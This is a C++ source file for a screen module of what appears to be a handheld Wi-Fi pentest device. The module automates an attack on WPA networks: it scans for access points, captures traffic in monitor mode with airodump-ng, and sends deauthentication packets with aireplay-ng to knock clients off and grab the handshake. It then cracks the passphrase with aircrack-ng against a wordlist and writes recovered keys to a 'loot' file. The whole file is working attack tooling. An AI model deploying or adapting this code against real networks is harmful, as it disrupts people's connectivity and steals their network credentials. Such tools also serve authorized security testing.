/*
 * SPDX-FileCopyrightText: 2026 M5Stack Technology CO LTD
 *
 * SPDX-License-Identifier: MIT
 */

#include "handshake_crack_screen.h"

#include "asset_manager.h"
#include "bindings.h"
#include "capabilities.h"
#include "focus_list.h"
#include "loot.h"
#include "network.h"
#include "theme.h"
#include "ui_const.h"
#include "wifi_monitor.h"
#include "wordlists.h"

#include <algorithm>
#include <cctype>
#include <sstream>

namespace screen {
namespace {

std::string lower(std::string value) {
    std::transform(value.begin(), value.end(), value.begin(), [](unsigned char c) {
        return static_cast<char>(std::tolower(c));
    });
    return value;
}

} // namespace

HandshakeCrackScreen::HandshakeCrackScreen(ModuleContext& context) : ModuleScreen(context) {}

HandshakeCrackScreen::~HandshakeCrackScreen() {
    stop_module();
}

void HandshakeCrackScreen::start_module() {
    if (!platform::binary_exists("airodump-ng") || !platform::binary_exists("aireplay-ng") ||
        !platform::binary_exists("aircrack-ng")) {
        set_state(State::Unavailable, "`airodump-ng`/`aireplay-ng`/`aircrack-ng` not installed (package: aircrack-ng).");
        return;
    }
    interface_ = platform::pick_monitor_interface();
    if (interface_.empty()) {
        set_state(State::Unavailable,
                  "No dedicated Wi-Fi radio for monitor mode (wlan0 is the uplink and is never switched).");
        return;
    }
    stopped_ = false;
    scan_output_.clear();
    output_.clear();
    aps_.clear();
    set_state(State::Running, "");
    phase_ = Phase::Scan;
    if (status_label_) {
        lv_label_set_text(status_label_, ("Scanning for WPA APs on " + interface_ + " ...").c_str());
    }
    const std::string script =
        "export PATH=\"$PATH:/usr/local/sbin:/usr/sbin:/sbin\"; ip link set " + interface_ +
        " up 2>/dev/null || true; timeout 30 iw dev " + interface_ + " scan 2>&1";
    if (!runner_.start({"/bin/sh", "-c", script}, &HandshakeCrackScreen::on_output_trampoline, this, {}, true)) {
        set_state(State::Failed, "Could not start scan.");
    }
}

void HandshakeCrackScreen::stop_module() {
    if (stopped_) {
        return;
    }
    stopped_ = true;
    clear_timers();
    runner_.stop();
    kick_runner_.stop();
    if (!monitor_iface_.empty() || !interface_.empty()) {
        platform::cleanup_monitor(interface_, monitor_iface_);
        monitor_iface_.clear();
    }
    phase_ = Phase::Idle;
}

void HandshakeCrackScreen::clear_timers() {
    if (kick_timer_) {
        lv_timer_delete(kick_timer_);
        kick_timer_ = nullptr;
    }
    if (capture_timer_) {
        lv_timer_delete(capture_timer_);
        capture_timer_ = nullptr;
    }
}

void HandshakeCrackScreen::build_module(lv_obj_t* module_area) {
    const lv_font_t* font = assets().load_standard_font(10, app::StandardFontWeight::Regular);
    const lv_font_t* face = font ? font : &lv_font_montserrat_10;

    status_label_ = lv_label_create(module_area);
    lv_obj_set_pos(status_label_, 4, 1);
    lv_obj_set_width(status_label_, 312);
    lv_obj_set_height(status_label_, 14);
    lv_label_set_long_mode(status_label_, LV_LABEL_LONG_DOT);
    lv_obj_set_style_text_font(status_label_, face, 0);
    reactive::bind_theme(status_label_, view_model().dark_mode_subject(), reactive::ThemeRole::Text);

    list_ = std::make_unique<view::widgets::FocusList>(module_area, view_model(), assets(), group());
    list_->build();
    lv_obj_set_height(list_->root(), 92);
    lv_obj_align(list_->root(), LV_ALIGN_TOP_MID, 0, 16);
    list_->set_on_activate([this](int32_t index) {
        if (phase_ == Phase::ApList && index >= 0 && static_cast<std::size_t>(index) < aps_.size()) {
            start_capture(static_cast<std::size_t>(index));
        }
    });

    result_label_ = lv_label_create(module_area);
    lv_obj_set_pos(result_label_, 4, 18);
    lv_obj_set_size(result_label_, 312, 88);
    lv_label_set_long_mode(result_label_, LV_LABEL_LONG_WRAP);
    lv_obj_set_style_text_font(result_label_, face, 0);
    reactive::bind_theme(result_label_, view_model().dark_mode_subject(), reactive::ThemeRole::Text);
    lv_obj_add_flag(result_label_, LV_OBJ_FLAG_HIDDEN);
}

void HandshakeCrackScreen::on_output_trampoline(void* owner, const std::string& text, bool exited) {
    static_cast<HandshakeCrackScreen*>(owner)->on_output(text, exited);
}

void HandshakeCrackScreen::on_output(const std::string& text, bool exited) {
    if (stopped_) {
        return;
    }
    if (phase_ == Phase::Scan) {
        if (scan_output_.size() < 512 * 1024) {
            scan_output_ += text;
        }
        if (exited) {
            populate_aps();
        }
        return;
    }
    if (phase_ == Phase::Capture) {
        if (output_.size() < 64 * 1024) {
            output_ += text;
        }
        if (exited && !capture_finishing_) {
            // airodump exited on its own (error or external stop): finish the
            // capture phase and attempt the crack on whatever was written.
            clear_timers();
            kick_runner_.stop();
            start_crack();
        }
        return;
    }
    if (phase_ == Phase::Crack) {
        if (output_.size() < 512 * 1024) {
            output_ += text;
        }
        if (result_label_) {
            lv_obj_remove_flag(result_label_, LV_OBJ_FLAG_HIDDEN);
            std::string tail = output_;
            if (tail.size() > 600) {
                tail = tail.substr(tail.size() - 600);
            }
            lv_label_set_text(result_label_, tail.c_str());
        }
        if (exited) {
            phase_ = Phase::Done;
            const std::string lowered = lower(output_);
            if (lowered.find("key found") != std::string::npos ||
                lowered.find("password:") != std::string::npos) {
                if (status_label_) {
                    lv_label_set_text(status_label_, "WPA PSK recovered");
                }
                if (result_label_) {
                    std::ostringstream out;
                    out << "HANDSHAKE CAPTURED + CRACKED\n\n" << output_.substr(output_.size() > 500 ? output_.size() - 500 : 0)
                        << "\n\nCap: " << cap_prefix_ << "-01.cap";
                    lv_label_set_text(result_label_, out.str().c_str());
                }
                const std::string path = platform::new_loot_path("wifi", "cracked_psk", ".txt");
                platform::write_loot_text(path, output_);
            }
            else {
                if (status_label_) {
                    lv_label_set_text(status_label_, "No PSK recovered");
                }
                if (result_label_) {
                    std::string tail = output_;
                    if (tail.size() > 600) {
                        tail = tail.substr(tail.size() - 600);
                    }
                    lv_label_set_text(result_label_, ("No handshake captured or PSK not in wordlist.\n\n" + tail).c_str());
                }
            }
        }
        return;
    }
}

void HandshakeCrackScreen::populate_aps() {
    aps_ = model::parse_iw_scan(scan_output_);
    // Only WPA-class APs can yield a crackable handshake.
    aps_.erase(std::remove_if(aps_.begin(),
                              aps_.end(),
                              [](const model::ApInfo& ap) { return lower(ap.security).find("wpa") == std::string::npos; }),
               aps_.end());
    std::stable_sort(aps_.begin(), aps_.end(), [](const model::ApInfo& a, const model::ApInfo& b) {
        return a.signal_dbm > b.signal_dbm;
    });
    show_aps();
}

void HandshakeCrackScreen::show_aps() {
    if (list_) {
        list_->clear();
    }
    if (aps_.empty()) {
        set_state(State::Failed, "No WPA-class APs found in the scan.");
        return;
    }
    phase_ = Phase::ApList;
    set_state(State::Running, "");
    if (status_label_) {
        lv_label_set_text(status_label_, "WPA APs (best signal first) - ENTER to capture:");
    }
    if (list_) {
        for (const model::ApInfo& ap : aps_) {
            std::ostringstream row;
            row << ap.bssid << "  ch" << ap.channel << "  " << ap.signal_dbm << " dBm  " << ap.security;
            list_->add_row(ap.ssid.empty() ? ap.bssid : ap.ssid, row.str(), true, view::ICON_HANDSHAKE);
        }
        list_->focus_selected();
    }
}

void HandshakeCrackScreen::start_capture(std::size_t ap_index) {
    selected_ap_ = ap_index;
    const model::ApInfo& ap = aps_[ap_index];
    target_bssid_ = ap.bssid;
    target_channel_ = ap.channel;
    cap_prefix_ = platform::new_loot_prefix("wifi", "handshake");
    if (cap_prefix_.empty()) {
        set_state(State::Failed, "Loot directory is not writable.");
        return;
    }
    monitor_iface_ = platform::attack_monitor_start(interface_);
    if (monitor_iface_.empty()) {
        // Fall back to an existing monitor interface if one is present.
        monitor_iface_ = platform::find_monitor_interface(interface_);
    }
    if (monitor_iface_.empty() || !platform::is_valid_interface_name(monitor_iface_)) {
        set_state(State::Failed, "Could not create monitor interface on " + interface_ + ".");
        return;
    }
    phase_ = Phase::Capture;
    stopped_ = false;
    if (status_label_) {
        lv_label_set_text(status_label_, ("Capturing handshake from " + target_bssid_ + " (ch" +
                                          std::to_string(target_channel_) + ") on " + monitor_iface_ + " ...").c_str());
    }
    capture_finishing_ = false;
    if (!runner_.start({"airodump-ng", "--band", "abg", "--channel", std::to_string(target_channel_),
                        "--bssid", target_bssid_, "--output-format", "pcap", "-w", cap_prefix_, monitor_iface_},
                       &HandshakeCrackScreen::on_output_trampoline, this, {}, true)) {
        set_state(State::Failed, "Could not start airodump-ng.");
        return;
    }
    // Capture runs for 20 s; the deauth kick fires at 3 s while airodump is
    // still active so the re-auth EAPOL frames are actually captured.
    kick_timer_ = lv_timer_create(kick_timer_cb, 3000, this);
    capture_timer_ = lv_timer_create(capture_timer_cb, 20000, this);
    if (kick_timer_) {
        lv_timer_set_auto_delete(kick_timer_, false);
        lv_timer_set_repeat_count(kick_timer_, 1);
    }
    if (capture_timer_) {
        lv_timer_set_auto_delete(capture_timer_, false);
        lv_timer_set_repeat_count(capture_timer_, 1);
    }
}

void HandshakeCrackScreen::kick_timer_cb(lv_timer_t* timer) {
    auto* self = static_cast<HandshakeCrackScreen*>(lv_timer_get_user_data(timer));
    if (!self) {
        return;
    }
    self->kick_timer_ = nullptr;
    lv_timer_delete(timer);
    if (self->stopped_ || self->phase_ != Phase::Capture) {
        return;
    }
    self->start_kick();
}

void HandshakeCrackScreen::capture_timer_cb(lv_timer_t* timer) {
    auto* self = static_cast<HandshakeCrackScreen*>(lv_timer_get_user_data(timer));
    if (!self) {
        return;
    }
    self->capture_timer_ = nullptr;
    lv_timer_delete(timer);
    if (!self->stopped_ && self->phase_ == Phase::Capture) {
        self->finish_capture();
    }
}

void HandshakeCrackScreen::start_kick() {
    if (stopped_) {
        return;
    }
    if (status_label_) {
        lv_label_set_text(status_label_, "Deauth kick while capturing ...");
    }
    // 5 deauth packets forces a client to re-auth while airodump is running,
    // so the EAPOL handshake lands in the capture.
    const std::vector<std::string> argv = {"aireplay-ng", "--deauth", "5", "-a", target_bssid_, monitor_iface_};
    if (!kick_runner_.start(argv, &HandshakeCrackScreen::kick_output_trampoline, this, {}, true)) {
        append_log("deauth kick failed to start\n");
    }
}

void HandshakeCrackScreen::kick_output_trampoline(void* owner, const std::string& text, bool exited) {
    (void)exited;
    auto* self = static_cast<HandshakeCrackScreen*>(owner);
    if (self && !self->stopped_) {
        self->append_log(text);
    }
}

void HandshakeCrackScreen::finish_capture() {
    if (capture_finishing_ || stopped_) {
        return;
    }
    capture_finishing_ = true;
    clear_timers();
    kick_runner_.stop();
    runner_.stop();
    start_crack();
}

void HandshakeCrackScreen::start_crack() {
    if (stopped_) {
        return;
    }
    phase_ = Phase::Crack;
    const std::string wordlist = platform::find_wordlist();
    if (wordlist.empty()) {
        set_state(State::Failed,
                  "No wordlist. Run System > Download wordlist (network required), or set THREATMATRIX_WORDLIST.");
        return;
    }
    if (status_label_) {
        lv_label_set_text(status_label_, "Cracking with aircrack-ng ...");
    }
    const std::string cap = cap_prefix_ + "-01.cap";
    const std::vector<std::string> argv = {"aircrack-ng", "-w", wordlist, cap};
    if (!runner_.start(argv, &HandshakeCrackScreen::on_output_trampoline, this, {}, false)) {
        set_state(State::Failed, "Could not start aircrack-ng.");
    }
}

void HandshakeCrackScreen::append_log(const std::string& text) {
    if (output_.size() < 512 * 1024) {
        output_ += text;
    }
}

std::unique_ptr<ModuleScreen> create_handshake_crack_screen(ModuleContext& context) {
    return std::make_unique<HandshakeCrackScreen>(context);
}

} // namespace screen
